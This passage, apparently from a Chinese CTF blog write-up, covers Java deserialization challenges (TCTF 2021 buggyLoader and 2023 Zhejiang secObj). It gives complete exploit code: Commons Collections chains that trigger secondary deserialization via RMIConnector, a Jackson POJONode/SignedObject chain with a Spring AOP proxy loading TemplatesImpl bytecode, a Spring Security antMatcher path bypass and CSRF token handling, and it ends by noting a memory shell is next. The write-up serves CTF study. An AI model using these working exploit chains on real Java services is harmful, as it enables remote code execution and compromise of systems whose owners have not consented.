        TiedMapEntry tiedMapEntry = new TiedMapEntry(lazyMap,rmiConnector);
        HashMap<Object, Object> hashMap1 = new HashMap<>();
        hashMap1.put(tiedMapEntry, "2");
        lazyMap.remove(rmiConnector);
        setFieldValue(lazyMap,"factory",connect);
        byte[] serialize = serialize(hashMap1);
        unserialize(serialize);
    }

}
```

‍

​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402291125971.png)

​

调用栈

```yaml
findRMIServerJRMP:1993, RMIConnector (javax.management.remote.rmi)
findRMIServer:1924, RMIConnector (javax.management.remote.rmi)
connect:287, RMIConnector (javax.management.remote.rmi)
connect:249, RMIConnector (javax.management.remote.rmi)
invoke0:-1, NativeMethodAccessorImpl (sun.reflect)
invoke:62, NativeMethodAccessorImpl (sun.reflect)
invoke:43, DelegatingMethodAccessorImpl (sun.reflect)
invoke:498, Method (java.lang.reflect)
transform:125, InvokerTransformer (org.apache.commons.collections.functors)
get:151, LazyMap (org.apache.commons.collections.map)
getValue:73, TiedMapEntry (org.apache.commons.collections.keyvalue)
hashCode:120, TiedMapEntry (org.apache.commons.collections.keyvalue)
hash:339, HashMap (java.util)
readObject:1413, HashMap (java.util)
```

‍

# 例题分析

‍

## [TCTF 2021]buggyLoader

<https://github.com/waderwu/javaDeserializeLabs>

‍

### 考点分析

‍

1. Java代码审计
2. Java RMIConnector 二次反序列化

‍

对传进来的data参数进行了hex的处理，处理过后用自定义的`MyObjectInputStream`​来处理字节，然后满足属性直接反序列化

​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402291125491.png)

​

先来看看​`hexStringToBytes`​

​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402291125644.png)

​

就是个hex解码而已

‍

然后看自定义的`MyObjectInputStream`​

​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402291125803.png)

​

可以看到重写了resolveClass方法，使用了`URLClassLoader.loadClass()`​而非默认的`Class.forName()`​去加载类

### 关于ResolveClass

在Java中，当使用`ObjectInputStream`​进行反序列化时，`resolveClass()`​方法会默认被调用，其作用就是对类进行验证和加载，具体来说，当反序列化一个对象时，如果该对象包含的类尚未被加载，那么`ObjectInputStream`​就会调用`resolveClass()`​方法来加载该类。resolveClass()方法的默认实现会使用当前线程的上下文`ClassLoader`​来加载类,即`Class.forName()`​

另外，`resolveClass()`​方法还可以用于防止恶意攻击，比如通过序列化和反序列化来注入恶意代码或者执行非法操作。通过在​`resolveClass()`​方法中实现自定义的安全检查逻辑，做一些过滤处理，例如过滤一些危险类JNDI、RMI、TemplatesImpl等，可以有效地增强反序列化的安全性。

‍

### 依赖

查看下依赖，可以发现存在CC的依赖，那么直接打CC就好了

​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402291125964.png)

​

‍

### 坑点

但是`URLClassLoader.loadClass()`​跟默认的`Class.forName()`​有啥区别呢？

区别在于`URLClassLoader.loadClass()`​不能够加载数组，举个例子：

```java
public class test {
    public static void main(String[] args) throws Exception{
        System.out.println(Class.forName("[[B"));  // class [[B
        System.out.println(URLClassLoader.getSystemClassLoader().loadClass("[[B"));  // ClassNotFoundException
    }
}
```

​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402291125117.png)

​

那么既然是因为这个，所以我们的数组的payload就无法使用了，因为在打CC的过程当中基本都会带上`ChainedTransformer`​来链式调用，或者在最后的Sink的点的时候会用到`TemplatesImpl`​来加载`byte[][]`​字节码，但是这里就都没办法使用了，当然了不使用`ChainedTransformer`​链式调用一个一个手动来触发也是可以的，但是因为存在`RMIConnector`​进行二次反序列化会更加方便，因为我们可以只需要单`InvokerTransformer`​来进行反射调用`connect()`​方法即可，那么写出EXP

```java
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.keyvalue.TiedMapEntry;
import org.apache.commons.collections.map.LazyMap;

import javax.management.remote.JMXServiceURL;
import javax.management.remote.rmi.RMIConnector;
import java.io.ByteArrayOutputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.util.Base64;
import java.util.HashMap;
import java.util.Map;

public class buggyLoader {
    public static void setFieldValue(Object obj,String fieldname,Object value)throws Exception{
        Field field = obj.getClass().getDeclaredField(fieldname);
        field.setAccessible(true);
        field.set(obj,value);
    }

    public static HashMap getObject() throws Exception{
        //cc6的HashMap链
        byte[] payloads = Files.readAllBytes(Paths.get("D:\\Security-Testing\\Java-Sec\\Java-Sec-Payload\\target\\classes\\Evail_Class\\Calc_Ab.class"));
        TemplatesImpl obj = new TemplatesImpl();
        setFieldValue(obj, "_bytecodes", new byte[][]{payloads});
        setFieldValue(obj, "_name", "a");
        setFieldValue(obj, "_tfactory", new TransformerFactoryImpl());

        Transformer transformer = new InvokerTransformer("newTransformer", new Class[]{}, new Object[]{});

        HashMap<Object, Object> map = new HashMap<>();
        Map<Object,Object> lazyMap = LazyMap.decorate(map, new ConstantTransformer(1));
        TiedMapEntry tiedMapEntry = new TiedMapEntry(lazyMap, obj);

        HashMap<Object, Object> expMap = new HashMap<>();
        expMap.put(tiedMapEntry, "test");
        lazyMap.remove(obj);

        setFieldValue(lazyMap,"factory", transformer);

        return expMap;
    }
    public static String bytesTohexString(byte[] bytes) {
        //题目要求16进制
        if (bytes == null)
            return null;
        StringBuilder ret = new StringBuilder(2 * bytes.length);
        for (int i = 0; i < bytes.length; i++) {
            int b = 0xF & bytes[i] >> 4;
            ret.append("0123456789abcdef".charAt(b));
            b = 0xF & bytes[i];
            ret.append("0123456789abcdef".charAt(b));
        }
        return ret.toString();
    }

    public static void main(String[] args) throws Exception {
        //获取exp的base64编码
        ByteArrayOutputStream tser = new ByteArrayOutputStream();
        ObjectOutputStream toser = new ObjectOutputStream(tser);
        toser.writeObject(getObject());
        toser.close();

        String exp= Base64.getEncoder().encodeToString(tser.toByteArray());

        //创建恶意的RMIConnector
        JMXServiceURL jmxServiceURL = new JMXServiceURL("service:jmx:rmi://");
        setFieldValue(jmxServiceURL, "urlPath", "/stub/"+exp);
        RMIConnector rmiConnector = new RMIConnector(jmxServiceURL, null);

        //使用InvokerTransformer 调用 connect 方法
        InvokerTransformer invokerTransformer = new InvokerTransformer("connect", null, null);

        HashMap<Object, Object> map = new HashMap<>();
        Map<Object,Object> lazyMap = LazyMap.decorate(map, new ConstantTransformer(1));
        TiedMapEntry tiedMapEntry = new TiedMapEntry(lazyMap, rmiConnector);

        HashMap<Object, Object> expMap = new HashMap<>();
        expMap.put(tiedMapEntry, "test");
        lazyMap.remove(rmiConnector);

        setFieldValue(lazyMap,"factory", invokerTransformer);

        //序列化
        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(baos);
        oos.writeUTF("SJTU");
        oos.writeInt(1896);
        oos.writeObject(expMap);
        oos.close();
        System.out.println(bytesTohexString(baos.toByteArray()));
    }
}
```

在序列化的时候加入他的属性即可成功RCE

​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402291125290.png)

​

‍

‍

## 2023浙江省赛 secObj

‍

考点：

1. Spring Security 权限绕过(设计缺陷)
2. Java代码审计
3. ‍

‍

给了jar，看目录结构如下

​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402291125463.png)

​

‍

### 权限绕过

‍

配置文件是端口，发现存在SecurityConfig先看这个

​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402291125604.png)

​

发现使用的`antMatcher`​的匹配方式并且后面并不是`/**`​直接随便绕过

因为在`antMatcher`​中 `/admin/*`​实际上只匹配一层资源，也就是只能匹配到`admin.do`​这样或者直接路由为`/admin`​这样

‍

但是很神奇的事情发生了，`admin`​仅仅是根路由，并不是直接映射的(我感觉是出题人设计缺陷吧)

​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402291125763.png)

​

直接访问`/admin/user/hello`​即可

​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402291125952.png)

​

‍

### 审计分析

其实有代码的就这个路由，传入一个data，使用自定义的反序列化写法进行反序列化

​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402291125108.png)

​

跟进下`MyObjectInputStream`​，一样是重写了​`resolveClass`​

​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402291125336.png)

​

禁用了这些关键字

```java
private static final String[] blackList = new String[]{"AbstractTranslet", "Templates", "TemplatesImpl", "javax.management", "swing", "awt", "fastjson"};
```

那么接下来就是来看怎么打反序列化了，存在以上黑名单而且发现只有一个jackson依赖可以利用，JDK自带的`TemplatesImpl`​也被过滤了，所以想到二次反序列化，那么问题就变成如何触发getter了

‍

### 二次反序列化

上面也讲到存在jackson关键依赖，所以我们就可以用jackson中的`POJONode`​来调用getter方法来触发SignedObject的二次反序列化

‍

但是这里遇到一个问题，二次打什么链呢？这里其实就是归结于如何调用getter的方法了，而这里的环境都是自带的jdk+spring，所以说多也不算多说少也不算少的方法，以下就写出方式的调用链(其实就是 1 2 3 排列组合为113 223 123这样子)，就写出一种EXP

‍

#### 方法一

```java
HashMap#readObject() -> HashMap#putVal() -> HotSwappableTargetSource#equals() -> XString#equals() -> ToStringBean#toString() ->POJONode#toString() -> SignedObject#getObject() -> BadAttributeValueExpException#readObject() -> BaseJsonNode#toString() -> TemplatesImpl#getOutputProperties()
```

‍

#### 方法二

```java
BadAttributeValueExpException#readObject() -> ToStringBean#toString() ->POJONode#toString() -> SignedObject#getObject() -> BadAttributeValueExpException#readObject() -> BaseJsonNode#toString() -> TemplatesImpl#getOutputProperties()
```

‍

#### 方法三

```java
HashMap#readObject() -> HashMap#putVal() -> HotSwappableTargetSource#equals() -> XString#equals() -> ToStringBean#toString() ->POJONode#toString() -> SignedObject#getObject() -> HashMap#readObject() -> HashMap#putVal() -> HotSwappableTargetSource#equals() -> XString#equals() -> ToStringBean#toString() ->POJONode#toString()  -> TemplatesImpl#getOutputProperties()
```

‍

```java
import MenShell.SpringMemShell;
import com.fasterxml.jackson.databind.node.POJONode;
import com.sun.org.apache.bcel.internal.Repository;
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xpath.internal.objects.XString;
import javassist.ClassPool;
import javassist.CtClass;
import javassist.CtMethod;
import org.springframework.aop.framework.AdvisedSupport;
import org.springframework.aop.target.HotSwappableTargetSource;

import javax.management.BadAttributeValueExpException;
import javax.xml.transform.Templates;
import java.io.ByteArrayOutputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.*;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.security.*;
import java.util.Base64;
import java.util.HashMap;

public class SignedObjectBAVEPoC {
    public static void main(String[] args) throws Exception {

        ClassPool pool = ClassPool.getDefault();
        CtClass ctClass0 = pool.get("com.fasterxml.jackson.databind.node.BaseJsonNode");
        CtMethod writeReplace = ctClass0.getDeclaredMethod("writeReplace");
        ctClass0.removeMethod(writeReplace);
        ctClass0.toClass();

        byte[] payloads = Files.readAllBytes(Paths.get("D:\\Security-Testing\\Java-Sec\\Java-Sec-Payload\\target\\classes\\Evail_Class\\Calc_Ab.class"));
        Templates templatesImpl = new TemplatesImpl();
        setFieldValue(templatesImpl, "_bytecodes", new byte[][]{payloads});
        setFieldValue(templatesImpl, "_name", "aaaa");
        setFieldValue(templatesImpl, "_tfactory", null);

        POJONode po1= new POJONode(makeTemplatesImplAopProxy(templatesImpl));
        BadAttributeValueExpException ba1= new BadAttributeValueExpException(1);
        setFieldValue(ba1,"val",po1);

        KeyPairGenerator keyPairGenerator = KeyPairGenerator.getInstance("DSA");
        keyPairGenerator.initialize(1024);
        KeyPair keyPair = keyPairGenerator.genKeyPair();
        PrivateKey privateKey = keyPair.getPrivate();
        Signature signingEngine = Signature.getInstance("DSA");
        SignedObject signedObject = new SignedObject( ba1, privateKey, signingEngine);

        POJONode jsonNodes = new POJONode(1);
        setFieldValue(jsonNodes,"_value",signedObject);
        HotSwappableTargetSource hotSwappableTargetSource1 = new HotSwappableTargetSource(jsonNodes);
        HotSwappableTargetSource hotSwappableTargetSource2 = new HotSwappableTargetSource(new XString("1"));
        HashMap hashMap = makeMap(hotSwappableTargetSource1, hotSwappableTargetSource2);

        ByteArrayOutputStream barr = new ByteArrayOutputStream();
        ObjectOutputStream objectOutputStream = new ObjectOutputStream(barr);
        objectOutputStream.writeObject(hashMap);
        objectOutputStream.close();

        String res = Base64.getEncoder().encodeToString(barr.toByteArray());
        System.out.println(res);
    }

    public static Object makeTemplatesImplAopProxy(Templates templates) throws Exception {
        AdvisedSupport advisedSupport = new AdvisedSupport();
        advisedSupport.setTarget(templates);
        Constructor constructor = Class.forName("org.springframework.aop.framework.JdkDynamicAopProxy").getConstructor(AdvisedSupport.class);
        constructor.setAccessible(true);
        InvocationHandler handler = (InvocationHandler) constructor.newInstance(advisedSupport);
        Object proxy = Proxy.newProxyInstance(ClassLoader.getSystemClassLoader(), new Class[]{Templates.class}, handler);
        return proxy;
    }
    private static void setFieldValue(Object obj, String field, Object arg) throws Exception{
        Field f = obj.getClass().getDeclaredField(field);
        f.setAccessible(true);
        f.set(obj, arg);
    }
    public static HashMap<Object, Object> makeMap (Object v1, Object v2 ) throws Exception {
        HashMap<Object, Object> s = new HashMap<>();
        setFieldValue(s, "size", 2);
        Class<?> nodeC;
        try {
            nodeC = Class.forName("java.util.HashMap$Node");
        }
        catch ( ClassNotFoundException e ) {
            nodeC = Class.forName("java.util.HashMap$Entry");
        }
        Constructor<?> nodeCons = nodeC.getDeclaredConstructor(int.class, Object.class, Object.class, nodeC);
        nodeCons.setAccessible(true);

        Object tbl = Array.newInstance(nodeC, 2);
        Array.set(tbl, 0, nodeCons.newInstance(0, v1, v1, null));
        Array.set(tbl, 1, nodeCons.newInstance(0, v2, v2, null));
        setFieldValue(s, "table", tbl);
        return s;
    }
}
```

‍

### 坑点

这里打过去的时候发现竟然报了403，可是就算没鉴权也应该是401才对

​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402291125482.png)

​

其实这里返回403的原因实际上是`Spring Security`​默认会开启csrf验证，如果要手动关闭这个CSRF的校验需要写入以下代码

```java
http.csrf().disable()
```

那么这里默认是开启的，所以我们需要去登录的接口处拿到我们的对应的Session+CSRFtoken才可以访问该路由

访问`/login`​

​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402291125655.png)

​

得到结果为

```bash
JSESSIONID=B2F26059AB6C4FF450F5CA7B8D1C9FDE;
_csrf=f25909d7-6384-4a3f-869e-9831e7f4de99
```

然后带着Cookie+csrf就可以RCE了，接下来就是直接打内存马的事情了

​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402291125826.png)

​

‍
